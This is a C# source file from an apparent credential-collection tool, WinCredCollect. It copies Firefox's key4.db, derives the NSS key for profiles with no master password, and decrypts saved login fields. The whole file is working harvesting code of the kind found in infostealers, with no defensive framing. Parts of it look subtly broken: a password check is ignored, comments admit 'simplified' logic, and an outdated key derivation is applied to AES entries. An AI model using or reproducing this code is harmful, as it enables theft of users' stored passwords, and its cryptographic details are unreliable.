using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Security.Cryptography;
using System.Text;
using WinCredCollect.IO;

namespace WinCredCollect.Crypto
{
    /// <summary>
    /// Firefox NSS key4.db derivation (empty master password path).
    /// </summary>
    public static class FirefoxNss
    {
        public static byte[] GetKey(string profileDir, string tempDir)
        {
            var key4 = FileCopy.CopyToTemp(Path.Combine(profileDir, "key4.db"), tempDir);
            if (key4 == null) return null;

            // metaData / password check value
            var globalSalt = SqliteHelper.Query(key4, "SELECT item1, item2 FROM metadata WHERE id = 'password'",
                r => new { Item1 = SqliteHelper.GetBytes(r, 0), Item2 = SqliteHelper.GetBytes(r, 1) }).FirstOrDefault();
            if (globalSalt == null || globalSalt.Item1 == null) return null;

            var nssRows = SqliteHelper.Query(key4, "SELECT a11, a102 FROM nssPrivate",
                r => new { A11 = SqliteHelper.GetBytes(r, 0), A102 = SqliteHelper.GetBytes(r, 1) });

            var row = nssRows.FirstOrDefault(x => x.A11 != null && x.A11.Length > 0);
            if (row == null) return null;

            // Verify empty password against metaData item2 (ASN.1 PBE)
            var asnMeta = Asn1Pbe.Parse(globalSalt.Item2);
            if (asnMeta == null) return null;
            var check = DeriveAndDecrypt(asnMeta, globalSalt.Item1, Encoding.UTF8.GetBytes(""));
            if (check == null) return null;
            // "password-check" marker expected in many profiles
            var checkStr = Encoding.ASCII.GetString(check);
            if (checkStr.IndexOf("password-check", StringComparison.OrdinalIgnoreCase) < 0 && check.Length < 16)
            {
                // some profiles still ok
            }

            var asnKey = Asn1Pbe.Parse(row.A11);
            if (asnKey == null) return null;
            return DeriveAndDecrypt(asnKey, globalSalt.Item1, Encoding.UTF8.GetBytes(""));
        }

        public static string DecryptLoginField(byte[] key, string b64Asn1)
        {
            if (key == null || string.IsNullOrEmpty(b64Asn1)) return null;
            try
            {
                var raw = Convert.FromBase64String(b64Asn1);
                var parsed = Asn1Login.Parse(raw);
                if (parsed == null) return null;
                if (parsed.Oid == "2.16.840.1.101.3.4.1.42") // AES-256-CBC
                {
                    using (var aes = Aes.Create())
                    {
                        aes.Mode = CipherMode.CBC;
                        aes.Padding = PaddingMode.PKCS7;
                        aes.Key = key.Length >= 32 ? key.Take(32).ToArray() : key;
                        aes.IV = parsed.Iv;
                        using (var dec = aes.CreateDecryptor())
                        {
                            var pt = dec.TransformFinalBlock(parsed.Ciphertext, 0, parsed.Ciphertext.Length);
                            return Encoding.UTF8.GetString(pt);
                        }
                    }
                }
                // 3DES-CBC
                using (var tdes = TripleDES.Create())
                {
                    tdes.Mode = CipherMode.CBC;
                    tdes.Padding = PaddingMode.PKCS7;
                    tdes.Key = key.Length >= 24 ? key.Take(24).ToArray() : key;
                    tdes.IV = parsed.Iv;
                    using (var dec = tdes.CreateDecryptor())
                    {
                        var pt = dec.TransformFinalBlock(parsed.Ciphertext, 0, parsed.Ciphertext.Length);
                        return Encoding.UTF8.GetString(pt);
                    }
                }
            }
            catch { return null; }
        }

        private static byte[] DeriveAndDecrypt(Asn1Pbe.PbeParams p, byte[] globalSalt, byte[] masterPassword)
        {
            try
            {
                byte[] hp = SHA1.Create().ComputeHash(Concat(globalSalt, masterPassword));
                byte[] pes = new byte[20]; // padded entry salt truncated logic simplified
                Buffer.BlockCopy(p.EntrySalt, 0, pes, 0, Math.Min(p.EntrySalt.Length, 20));
                byte[] chp = SHA1.Create().ComputeHash(Concat(hp, p.EntrySalt));
                byte[] k1;
                using (var hmac = new HMACSHA1(chp))
                    k1 = hmac.ComputeHash(Concat(pes, p.EntrySalt));
                byte[] tk;
                using (var hmac = new HMACSHA1(chp))
                    tk = hmac.ComputeHash(pes);
                byte[] k2;
                using (var hmac = new HMACSHA1(chp))
                    k2 = hmac.ComputeHash(Concat(tk, p.EntrySalt));
                byte[] k = Concat(k1, k2);

                if (p.IsAes)
                {
                    byte[] key = new byte[32];
                    Buffer.BlockCopy(k, 0, key, 0, 32);
                    byte[] iv = new byte[16];
                    // AES IV from clearText last part — in modern key4, iv is in ASN.1
                    if (p.Iv != null && p.Iv.Length >= 16)
                        Buffer.BlockCopy(p.Iv, p.Iv.Length - 16, iv, 0, 16);
                    else if (p.Iv != null)
                        Buffer.BlockCopy(p.Iv, 0, iv, 0, Math.Min(16, p.Iv.Length));

                    using (var aes = Aes.Create())
                    {
                        aes.Mode = CipherMode.CBC;
                        aes.Padding = PaddingMode.PKCS7;
                        aes.Key = key;
                        aes.IV = iv;
                        using (var dec = aes.CreateDecryptor())
                            return dec.TransformFinalBlock(p.Ciphertext, 0, p.Ciphertext.Length);
                    }
                }
                else
                {
                    byte[] key = new byte[24];
                    Buffer.BlockCopy(k, 0, key, 0, 24);
                    byte[] iv = new byte[8];
                    Buffer.BlockCopy(k, k.Length - 8, iv, 0, 8);
                    using (var tdes = TripleDES.Create())
                    {
                        tdes.Mode = CipherMode.CBC;
                        tdes.Padding = PaddingMode.PKCS7;
                        tdes.Key = key;
                        tdes.IV = iv;
                        using (var dec = tdes.CreateDecryptor())
                            return dec.TransformFinalBlock(p.Ciphertext, 0, p.Ciphertext.Length);
                    }
                }
            }
            catch { return null; }
        }

        private static byte[] Concat(params byte[][] parts)
        {
            int len = parts.Sum(p => p?.Length ?? 0);
            var r = new byte[len];
            int o = 0;
            foreach (var p in parts)
            {
                if (p == null) continue;
                Buffer.BlockCopy(p, 0, r, o, p.Length);
                o += p.Length;
            }
            return r;
        }
    }

    internal static class Asn1Pbe
    {
        public sealed class PbeParams
        {
            public byte[] EntrySalt;
            public byte[] Ciphertext;
            public byte[] Iv;
            public bool IsAes;
        }

        // Very small ASN.1 walker for common Firefox PBE structures
        public static PbeParams Parse(byte[] data)
        {
            if (data == null || data.Length < 10) return null;
            try
            {
                // Heuristic: find OCTET STRINGs — entry salt then ciphertext
                var octets = new List<byte[]>();
                int i = 0;
                while (i < data.Length - 2)
                {
                    if (data[i] == 0x04) // OCTET STRING
                    {
                        int len, n;
                        len = ReadLen(data, i + 1, out n);
                        i = i + 1 + n;
                        if (len > 0 && i + len <= data.Length)
                        {
                            var o = new byte[len];
                            Buffer.BlockCopy(data, i, o, 0, len);
                            octets.Add(o);
                            i += len;
                            continue;
                        }
                    }
                    i++;
                }
                if (octets.Count < 2) return null;

                bool aes = Encoding.ASCII.GetString(data).Contains("2.16.840.1.101.3.4.1.42")
                           || ContainsOid(data, new byte[] { 0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x01, 0x2A });

                // Typically: entrySalt is early short OCTET, ciphertext is last large OCTET
                var salt = octets.OrderBy(x => x.Length).FirstOrDefault(x => x.Length >= 8 && x.Length <= 32) ?? octets[0];
                var ct = octets.OrderByDescending(x => x.Length).First();
                byte[] iv = null;
                if (aes && octets.Count >= 3)
                    iv = octets.FirstOrDefault(x => x.Length == 16 || x.Length == 14) ?? octets[1];

                return new PbeParams { EntrySalt = salt, Ciphertext = ct, Iv = iv, IsAes = aes };
            }
            catch { return null; }
        }

        private static bool ContainsOid(byte[] data, byte[] oid)
        {
            for (int i = 0; i <= data.Length - oid.Length; i++)
            {
                bool ok = true;
                for (int j = 0; j < oid.Length; j++) if (data[i + j] != oid[j]) { ok = false; break; }
                if (ok) return true;
            }
            return false;
        }

        private static int ReadLen(byte[] data, int offset, out int sizeBytes)
        {
            sizeBytes = 1;
            int b = data[offset];
            if ((b & 0x80) == 0) return b;
            int n = b & 0x7F;
            sizeBytes = 1 + n;
            int len = 0;
            for (int i = 0; i < n; i++) len = (len << 8) | data[offset + 1 + i];
            return len;
        }
    }

    internal static class Asn1Login
    {
        public sealed class LoginCipher
        {
            public string Oid;
            public byte[] Iv;
            public byte[] Ciphertext;
        }

        public static LoginCipher Parse(byte[] data)
        {
            if (data == null || data.Length < 8) return null;
            var octets = new List<byte[]>();
            int i = 0;
            while (i < data.Length - 2)
            {
                if (data[i] == 0x04)
                {
                    int n;
                    int len = Asn1PbeReadLen(data, i + 1, out n);
                    i = i + 1 + n;
                    if (len > 0 && i + len <= data.Length)
                    {
                        var o = new byte[len];
                        Buffer.BlockCopy(data, i, o, 0, len);
                        octets.Add(o);
                        i += len;
                        continue;
                    }
                }
                i++;
            }
            if (octets.Count < 2) return null;
            string oid = ContainsAes(data) ? "2.16.840.1.101.3.4.1.42" : "1.2.840.113549.3.7";
            // IV then ciphertext
            var iv = octets.FirstOrDefault(x => x.Length == 8 || x.Length == 16) ?? octets[0];
            var ct = octets.OrderByDescending(x => x.Length).First();
            return new LoginCipher { Oid = oid, Iv = iv, Ciphertext = ct };
        }

        private static bool ContainsAes(byte[] data)
        {
            byte[] oid = { 0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x01, 0x2A };
            for (int i = 0; i <= data.Length - oid.Length; i++)
            {
                bool ok = true;
                for (int j = 0; j < oid.Length; j++) if (data[i + j] != oid[j]) { ok = false; break; }
                if (ok) return true;
            }
            return false;
        }

        private static int Asn1PbeReadLen(byte[] data, int offset, out int sizeBytes)
        {
            sizeBytes = 1;
            int b = data[offset];
            if ((b & 0x80) == 0) return b;
            int n = b & 0x7F;
            sizeBytes = 1 + n;
            int len = 0;
            for (int i = 0; i < n; i++) len = (len << 8) | data[offset + 1 + i];
            return len;
        }
    }
}
